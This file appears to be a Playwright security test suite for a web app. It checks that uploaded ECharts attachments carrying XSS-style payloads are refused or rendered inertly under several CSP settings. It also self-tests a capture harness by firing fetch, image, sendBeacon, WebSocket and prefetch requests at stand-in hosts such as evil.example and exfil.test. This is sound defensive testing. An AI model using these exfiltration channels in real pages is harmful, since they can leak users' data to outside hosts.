  if (probe.htmlTooltipActive) {
    // Bounded settle margin: let injected img onerror handlers fire on mutant.
    await page.waitForTimeout(250)
  }
  return probe
}

for (const mode of ['none', 'go', 'nginx'] as const) {
  test(`uploaded ECharts attachments sanitize EVALISH, harden HTML tooltips to richText, and guard shape-probed JSON under CSP=${mode}`, async ({
    page,
  }) => {
    const errors = watchRuntimeErrors(page)
    await startServer(mode, basePort + { go: 0, nginx: 1, none: 2 }[mode])
    const beacons = await watchBeacons(page, modePort(mode))
    await openFailAttachmentsTab(page, mode, errors)

    // E1: att-echarts-run6 (EVALISH javascript: + img onerror) -> refused inline + fullscreen, zero <canvas>
    const run6Row = page.locator('[data-testid="composed-attachments"] .att[data-att-id="att-echarts-run6"]')
    await run6Row.locator('button.att-main').click()
    await run6Row
      .locator('[data-testid="att-preview-echarts"] [data-testid="echarts-error"], [data-testid="att-preview-echarts"] canvas')
      .first()
      .waitFor({ state: 'visible', timeout: 15_000 })
    if ((await run6Row.locator('canvas').count()) > 0) {
      await hoverAttachmentCanvas(page, 'att-echarts-run6')
    }
    const run6Err = run6Row.locator('[data-testid="echarts-error"]')
    await expect.soft(run6Err, 'E1: att-echarts-run6 must render echarts-error inline').toBeVisible({ timeout: 1_000 })
    await expect
      .soft(run6Err, 'E1: echarts-error must have role="alert"')
      .toHaveAttribute('role', 'alert', { timeout: 1_000 })
    expect.soft(await run6Row.locator('canvas').count(), 'E1: zero <canvas> may mount for att-echarts-run6').toBe(0)

    // E1 fullscreen parity: modal renders echarts-error, zero <canvas>
    await run6Row.locator('.att-actions button[title*="fullscreen"]').click()
    const modal = page.locator('[data-testid="att-modal"]')
    await expect.soft(modal, 'E1: fullscreen modal must open').toBeVisible()
    await modal
      .locator('[data-testid="echarts-error"], canvas, .att-modal-code-wrap')
      .first()
      .waitFor({ state: 'visible', timeout: 15_000 })
    await expect
      .soft(modal.locator('[data-testid="echarts-error"]'), 'E1: fullscreen modal must render echarts-error')
      .toBeVisible({ timeout: 1_000 })
    await expect
      .soft(modal.locator('[data-testid="echarts-error"]'), 'E1: fullscreen echarts-error must carry role="alert"')
      .toHaveAttribute('role', 'alert', { timeout: 1_000 })
    expect.soft(await modal.locator('canvas').count(), 'E1: zero <canvas> in fullscreen modal').toBe(0)
    await page.locator('[data-testid="tor-fullscreen-close"]').click()
    await expect.soft(modal).toBeHidden()
    await run6Row.locator('button.att-main').click()

    // E2: att-echarts-html (HTML-only + same/cross-origin beacons + onerror + per-series HTML tooltip)
    const htmlRow = page.locator('[data-testid="composed-attachments"] .att[data-att-id="att-echarts-html"]')
    await htmlRow.locator('button.att-main').click()
    await expect(htmlRow.locator('[data-testid="att-preview-echarts"] canvas').first()).toBeVisible({
      timeout: 15_000,
    })
    const htmlProbe = await hoverAttachmentCanvas(page, 'att-echarts-html')
    expect.soft(htmlProbe.foundInstance, 'E2: live ECharts instance must be found').toBe(true)
    expect.soft(htmlProbe.renderMode, 'E2: top-level tooltip.renderMode must be richText').toBe('richText')
    expect.soft(htmlProbe.confine, 'E2: top-level tooltip.confine must be true').toBe(true)
    expect
      .soft(htmlProbe.seriesTooltipModes.length, 'E2: per-series tooltip must be present on live option')
      .toBeGreaterThan(0)
    for (const sTip of htmlProbe.seriesTooltipModes) {
      expect.soft(sTip.renderMode, 'E2: per-series tooltip.renderMode must be richText').toBe('richText')
      expect.soft(sTip.confine, 'E2: per-series tooltip.confine must be true').toBe(true)
    }
    expect
      .soft(htmlProbe.tspans.length, 'E2: visible ZRender TSpan tooltip text must render on canvas')
      .toBeGreaterThan(0)
    expect.soft(htmlProbe.tspans.join(' '), 'E2: canvas TSpan draws literal markup inertly').toContain('<img')
    expect.soft(htmlProbe.htmlTooltipActive, 'E2: no HTML tooltip DOM may render').toBe(false)
    await htmlRow.locator('button.att-main').click()

    // E3a: att-echarts-shape (bare application/json HTML-only) -> hardens onto non-zero canvas
    const shapeRow = page.locator('[data-testid="composed-attachments"] .att[data-att-id="att-echarts-shape"]')
    await shapeRow.locator('button.att-main').click()
    await expect(shapeRow.locator('[data-testid="att-preview-echarts"] canvas').first()).toBeVisible({
      timeout: 15_000,
    })
    const shapeProbe = await hoverAttachmentCanvas(page, 'att-echarts-shape')
    expect.soft(shapeProbe.foundInstance, 'E3a: shape-probed ECharts instance must be found').toBe(true)
    expect.soft(shapeProbe.renderMode, 'E3a: shape-probed tooltip.renderMode must be richText').toBe('richText')
    expect.soft(shapeProbe.confine, 'E3a: shape-probed tooltip.confine must be true').toBe(true)
    expect
      .soft(shapeProbe.tspans.length, 'E3a: shape-probed chart must render visible ZRender TSpan text')
      .toBeGreaterThan(0)
    expect.soft(shapeProbe.htmlTooltipActive, 'E3a: no HTML tooltip DOM may render').toBe(false)
    await shapeRow.locator('button.att-main').click()

    // E3b: att-echarts-shape-evalish (bare application/json EVALISH) -> refused with echarts-error + Source code
    const shapeEvalRow = page.locator(
      '[data-testid="composed-attachments"] .att[data-att-id="att-echarts-shape-evalish"]',
    )
    await shapeEvalRow.locator('button.att-main').click()
    await shapeEvalRow
      .locator('[data-testid="att-preview-echarts"] [data-testid="echarts-error"], [data-testid="att-preview-echarts"] canvas')
      .first()
      .waitFor({ state: 'visible', timeout: 15_000 })
    if ((await shapeEvalRow.locator('canvas').count()) > 0) {
      await hoverAttachmentCanvas(page, 'att-echarts-shape-evalish')
    }
    const shapeEvalErr = shapeEvalRow.locator('[data-testid="echarts-error"]')
    await expect
      .soft(shapeEvalErr, 'E3b: EVALISH shape-probed JSON must render echarts-error')
      .toBeVisible({ timeout: 1_000 })
    await expect.soft(shapeEvalErr).toHaveAttribute('role', 'alert', { timeout: 1_000 })
    expect.soft(await shapeEvalRow.locator('canvas').count(), 'E3b: zero <canvas> for EVALISH shape JSON').toBe(0)
    await expect
      .soft(shapeEvalRow.locator('.att-actions button[title="Source code"]'), 'E3b: Source code toggle stays available')
      .toBeVisible()

    const injected = await page.evaluate(() => ({
      imgs: document.querySelectorAll(
        '#attRun6Img, #attHtmlSameBeacon, #attHtmlCrossBeacon, #attHtmlImg, #attSeriesSameBeacon, #attSeriesCrossBeacon, #attSeriesImg, #attShapeBeacon, #attShapeImg, #attShapeEvalImg, img[onerror], img[src="x"]',
      ).length,
      links: document.querySelectorAll('#attRun6Link, a[href^="javascript:"]').length,
    }))
    expect.soft(injected.imgs, 'E1-E3: zero injected <img> elements in DOM').toBe(0)
    expect.soft(injected.links, 'E1-E3: zero injected javascript: <a> elements in DOM').toBe(0)
    const fetchCalls = await readUnexpectedFetchCalls(page, modePort(mode))
    expect.soft(beacons.sameOrigin, 'E1-E3: zero same-origin beacon requests').toEqual([])
    expect.soft(beacons.crossOrigin, 'E1-E3: zero cross-origin beacon requests').toEqual([])
    expect.soft(beacons.websockets, 'E1-E3: zero WebSocket connections').toEqual([])
    expect.soft(fetchCalls.sameOrigin, 'E1-E3: zero unexpected same-origin fetch calls').toEqual([])
    expect.soft(fetchCalls.crossOrigin, 'E1-E3: zero unexpected cross-origin fetch calls').toEqual([])

    const fired = await probeBeaconFired(page, [
      'att-run6-img-ran',
      'att-run6-link-ran',
      'att-html-img-ran',
      'att-html-series-ran',
      'att-shape-img-ran',
      'att-shape-eval-ran',
      'att-shape-eval-link',
    ])
    expect.soft(fired, 'E1-E3: zero JS payload probes may execute').toEqual([])
    expect.soft(errors.pageErrors, 'E1-E3: zero uncaught pageerrors').toEqual([])
    expect.soft(errors.consoleErrors, 'E1-E3: zero console errors (including CSP violations)').toEqual([])
  })
}

for (const mode of ['none', 'go', 'nginx'] as const) {
  test(`uploaded ECharts attachments refuse canvas/richText image-URL vectors (att-echarts-imgurl) under CSP=${mode}`, async ({
    page,
  }) => {
    const errors = watchRuntimeErrors(page)
    await startServer(mode, basePort + { go: 0, nginx: 1, none: 2 }[mode])
    const beacons = await watchBeacons(page, modePort(mode))
    await openFailAttachmentsTab(page, mode, errors)

    // Exercise all three split image-URL vector attachments so:
    //   - att-echarts-imgurl pins image:// and protocol-relative image:////
    //   - att-echarts-imgurl-empty pins emptyimage:// (series[].symbol) and
    //     emptyImage:// (series[].itemStyle.decal.symbol) independently so
    //     re-anchoring /image:\/\//i back to /^\s*image:\/\//i mounts and
    //     fires live beacons
    //   - att-echarts-imgurl-bg pins own-string { image } objects (root bg
    //     bare-relative, tooltip.backgroundColor, axisLabel rich.*.backgroundColor)
    for (const attId of ['att-echarts-imgurl', 'att-echarts-imgurl-empty', 'att-echarts-imgurl-bg'] as const) {
      const row = page.locator(`[data-testid="composed-attachments"] .att[data-att-id="${attId}"]`)
      await row.locator('button.att-main').click()
      await row
        .locator('[data-testid="att-preview-echarts"] [data-testid="echarts-error"], [data-testid="att-preview-echarts"] canvas')
        .first()
        .waitFor({ state: 'visible', timeout: 15_000 })

      const canvasCount = await row.locator('canvas').count()
      if (canvasCount > 0) {
        // Mutant path: hover mounted canvas so hover-triggered tooltip.backgroundColor { image } fires too.
        await hoverAttachmentCanvas(page, attId)
      }
      // Bounded settle margin: let any async ZRender loadImage() request dispatch on mutant.
      await page.waitForTimeout(250)

      const err = row.locator('[data-testid="echarts-error"]')
      await expect.soft(err, `E4 (${attId}): must render echarts-error refusal`).toBeVisible({ timeout: 1_000 })
      await expect
        .soft(err, `E4 (${attId}): echarts-error must carry role="alert"`)
        .toHaveAttribute('role', 'alert', { timeout: 1_000 })
      expect.soft(canvasCount, `E4 (${attId}): zero <canvas> may mount`).toBe(0)
      await row.locator('button.att-main').click()
    }

    const fetchCalls = await readUnexpectedFetchCalls(page, modePort(mode))
    expect.soft(beacons.sameOrigin, 'E4: zero same-origin beacons on open or hover').toEqual([])
    expect.soft(beacons.crossOrigin, 'E4: zero cross-origin beacons on open or hover').toEqual([])
    expect.soft(beacons.websockets, 'E4: zero WebSocket connections on open or hover').toEqual([])
    expect.soft(fetchCalls.sameOrigin, 'E4: zero unexpected same-origin fetch calls on open or hover').toEqual([])
    expect.soft(fetchCalls.crossOrigin, 'E4: zero unexpected cross-origin fetch calls on open or hover').toEqual([])
    expect.soft(errors.pageErrors, 'E4: zero uncaught pageerrors').toEqual([])
    expect.soft(errors.consoleErrors, 'E4: zero console errors (including img-src CSP violations)').toEqual([])
  })
}

// --- 6. watchBeacons capture harness self-test (BS1–BS4 across CSP modes) --------

for (const mode of ['none', 'go', 'nginx'] as const) {
  test(`watchBeacons self-test catches all four blind-spot channels under CSP=${mode}`, async ({ page }) => {
    const errors = watchRuntimeErrors(page)
    const port = basePort + { go: 0, nginx: 1, none: 2 }[mode]
    await startServer(mode, port)
    const origin = modePort(mode)
    const beacons = await watchBeacons(page, origin)
    // Stub only /src/main.ts so the self-test runs against the real serve-src
    // HTML, real shipped CSP header, and real probe-init.js without compiling
    // the full 5,000-module SPA graph.
    await page.route(`${origin}/src/main.ts`, (route) =>
      route.fulfill({ status: 200, contentType: 'text/javascript', body: 'export {}' }),
    )
    await page.goto(`${origin}/`, { waitUntil: 'domcontentloaded' })
    await page.evaluate(() => {
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ;(window as any).__probeCalls.length = 0
    })

    // Fire probe exfiltrations across all four blind-spot classes:
    //   BS1: patched window.fetch (same-origin beacon, cross-origin keepalive,
    //        arbitrary path) + malformed URL fail-closed check
    //   BS2: nested /__beacon/nested/* (same-origin, allowlisted-prefix preemption, cross-origin)
    //   BS3: arbitrary host/path <img> and navigator.sendBeacon
    //   BS4: WebSocket (same-origin & cross-origin) + <link rel="prefetch">
    await page.evaluate((p) => {
      // BS1: patched fetch
      void fetch('/__beacon?via=bs1-self')
      void fetch('http://exfil.test/leak-keepalive', { keepalive: true })
      void fetch('/secret-exfil-fetch')
      // Synthetic malformed raw entry (verifies readUnexpectedFetchCalls fails closed)
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      ;(window as any).__probeCalls.push('http://[::1')

      // BS2: nested beacon paths (including under allowlisted /projects/ prefix)
      const imgNestedSame = new Image()
      imgNestedSame.src = '/__beacon/nested/a'
      const imgNestedPreempt = new Image()
      imgNestedPreempt.src = '/projects/__beacon/nested/preempt'
      const imgNestedCross = new Image()
      imgNestedCross.src = 'http://other.test/__beacon/nested/b'

      // BS3: arbitrary host/path images + sendBeacon
      const imgArbSame = new Image()
      imgArbSame.src = '/secret-exfil.png'
      const imgArbCross = new Image()
      imgArbCross.src = 'https://evil.example/leak.png'
      navigator.sendBeacon('/sb-exfil', 'x')
      navigator.sendBeacon('https://evil.example/sb', 'x')

      // BS4: WebSocket + <link rel="prefetch">
      // Use a distinct loopback host (127.0.0.2, cross-origin vs 127.0.0.1) so
      // cross-origin WebSocket never stalls on external DNS resolution for .test
      // domains under offline/slow resolvers while still failing connect-src 'self'.
      try {
        new WebSocket(`ws://127.0.0.1:${p}/__ws_exfil`)
      } catch {
        /* recorded by listener / CSP */
      }
      try {
        new WebSocket('ws://127.0.0.2:18999/ws-leak')
      } catch {
        /* blocked by CSP connect-src in go/nginx */
      }
      const prefSame = document.createElement('link')
      prefSame.rel = 'prefetch'
      prefSame.href = '/prefetch-same'
      document.head.appendChild(prefSame)
      const prefCross = document.createElement('link')
      prefCross.rel = 'prefetch'
      prefCross.href = 'http://evil.example/prefetch-cross'
      document.head.appendChild(prefCross)
    }, port)

    // Poll for the browser's async dispatches (img, sendBeacon, prefetch, WebSocket,
    // and Blink CSP console errors) instead of a fixed sleep (test-strategy: no oracle
    // waits on a transient state). Bounded at 5 s (quiet reading ~50 ms -> ~100x margin).
    // Catch on timeout so the per-channel expect.soft lines below name every missing arm.
    try {
      await expect
        .poll(
          () => {
            const hasSame =
              beacons.sameOrigin.includes(`${origin}/__beacon/nested/a`) &&
              beacons.sameOrigin.includes(`${origin}/projects/__beacon/nested/preempt`) &&
              beacons.sameOrigin.includes(`${origin}/secret-exfil.png`) &&
              beacons.sameOrigin.includes(`${origin}/sb-exfil`) &&
              beacons.sameOrigin.includes(`${origin}/prefetch-same`)
            const hasSameWs = beacons.websockets.includes(`ws://127.0.0.1:${port}/__ws_exfil`)
            const hasCross =
              mode === 'go'
                ? errors.consoleErrors.some((e) => e.includes('http://other.test/__beacon/nested/b')) &&
                  errors.consoleErrors.some((e) => e.includes('https://evil.example/leak.png')) &&
                  errors.consoleErrors.some((e) => e.includes('https://evil.example/sb')) &&
                  errors.consoleErrors.some((e) => e.includes('ws://127.0.0.2:18999/ws-leak')) &&
                  errors.consoleErrors.some((e) => e.includes('http://evil.example/prefetch-cross'))
                : mode === 'nginx'
                  ? beacons.crossOrigin.includes('http://other.test/__beacon/nested/b') &&
                    beacons.crossOrigin.includes('https://evil.example/leak.png') &&
                    beacons.crossOrigin.includes('https://evil.example/sb') &&
                    beacons.crossOrigin.includes('http://evil.example/prefetch-cross') &&
                    errors.consoleErrors.some((e) => e.includes('ws://127.0.0.2:18999/ws-leak'))
                  : beacons.crossOrigin.includes('http://other.test/__beacon/nested/b') &&
                    beacons.crossOrigin.includes('https://evil.example/leak.png') &&
                    beacons.crossOrigin.includes('https://evil.example/sb') &&
                    beacons.crossOrigin.includes('http://evil.example/prefetch-cross') &&
                    beacons.websockets.includes('ws://127.0.0.2:18999/ws-leak')
            return hasSame && hasSameWs && hasCross
          },
          { timeout: 5_000, intervals: [50] },
        )
        .toBe(true)
    } catch {
      /* per-channel expect.soft assertions below report the exact missing arm(s) */
    }

    // BS1: patched fetch log + malformed-URL fail-closed
    const fetchCalls = await readUnexpectedFetchCalls(page, origin)
    expect.soft(fetchCalls.sameOrigin, 'BS1: same-origin fetch beacons caught').toEqual(
      expect.arrayContaining([`${origin}/__beacon?via=bs1-self`, `${origin}/secret-exfil-fetch`]),
    )
    expect.soft(fetchCalls.crossOrigin, 'BS1: cross-origin keepalive fetch + malformed URL fail-closed caught').toEqual(
      expect.arrayContaining(['http://exfil.test/leak-keepalive', 'http://[::1']),
    )

    // BS2: nested beacon paths (same-origin always routed; cross-origin routed in none/nginx, CSP-blocked in go)
    expect.soft(beacons.sameOrigin, 'BS2: nested same-origin & preempted beacon paths caught').toEqual(
      expect.arrayContaining([`${origin}/__beacon/nested/a`, `${origin}/projects/__beacon/nested/preempt`]),
    )
    if (mode === 'go') {
      expect
        .soft(
          errors.consoleErrors.some((e) => e.includes('http://other.test/__beacon/nested/b') && e.includes('img-src')),
          'BS2 (CSP=go): cross-origin nested beacon blocked by img-src CSP',
        )
        .toBe(true)
    } else {
      expect
        .soft(beacons.crossOrigin, `BS2 (CSP=${mode}): cross-origin nested beacon caught`)
        .toContain('http://other.test/__beacon/nested/b')
    }

    // BS3: arbitrary host/path img + sendBeacon
    expect.soft(beacons.sameOrigin, 'BS3: arbitrary same-origin img & sendBeacon caught').toEqual(
      expect.arrayContaining([`${origin}/secret-exfil.png`, `${origin}/sb-exfil`]),
    )
    if (mode === 'go') {
      expect
        .soft(
          errors.consoleErrors.some((e) => e.includes('https://evil.example/leak.png') && e.includes('img-src')),
          'BS3 (CSP=go): arbitrary cross-origin img blocked by img-src CSP',
        )
        .toBe(true)
      expect
        .soft(
          errors.consoleErrors.some((e) => e.includes('https://evil.example/sb') && e.includes('connect-src')),
          'BS3 (CSP=go): arbitrary cross-origin sendBeacon blocked by connect-src CSP',
        )
        .toBe(true)
    } else {
      expect.soft(beacons.crossOrigin, `BS3 (CSP=${mode}): arbitrary cross-origin img & sendBeacon caught`).toEqual(
        expect.arrayContaining(['https://evil.example/leak.png', 'https://evil.example/sb']),
      )
    }

    // BS4: WebSocket (same-origin caught by page.on('websocket'); cross-origin caught in none, CSP-blocked in go & nginx)
    expect
      .soft(beacons.websockets, 'BS4: same-origin WebSocket caught by page.on(websocket)')
      .toContain(`ws://127.0.0.1:${port}/__ws_exfil`)
    if (mode === 'none') {
      expect
        .soft(beacons.websockets, 'BS4 (CSP=none): cross-origin WebSocket caught by page.on(websocket)')
        .toContain('ws://127.0.0.2:18999/ws-leak')
    } else {
      expect
        .soft(
          errors.consoleErrors.some((e) => e.includes('ws://127.0.0.2:18999/ws-leak') && e.includes('connect-src')),
          `BS4 (CSP=${mode}): cross-origin WebSocket blocked by native Blink connect-src CSP`,
        )
        .toBe(true)
    }

    // BS4: <link rel="prefetch"> (routed HTTP in Chromium)
    expect
      .soft(beacons.sameOrigin, 'BS4: same-origin <link rel="prefetch"> caught by catch-all route')
      .toContain(`${origin}/prefetch-same`)
    if (mode === 'go') {
      expect
        .soft(
          errors.consoleErrors.some((e) => e.includes('http://evil.example/prefetch-cross') && e.includes('default-src')),
          'BS4 (CSP=go): cross-origin <link rel="prefetch"> blocked by default-src CSP',
        )
        .toBe(true)
    } else {
      expect
        .soft(beacons.crossOrigin, `BS4 (CSP=${mode}): cross-origin <link rel="prefetch"> caught by catch-all route`)
        .toContain('http://evil.example/prefetch-cross')
    }
  })
}
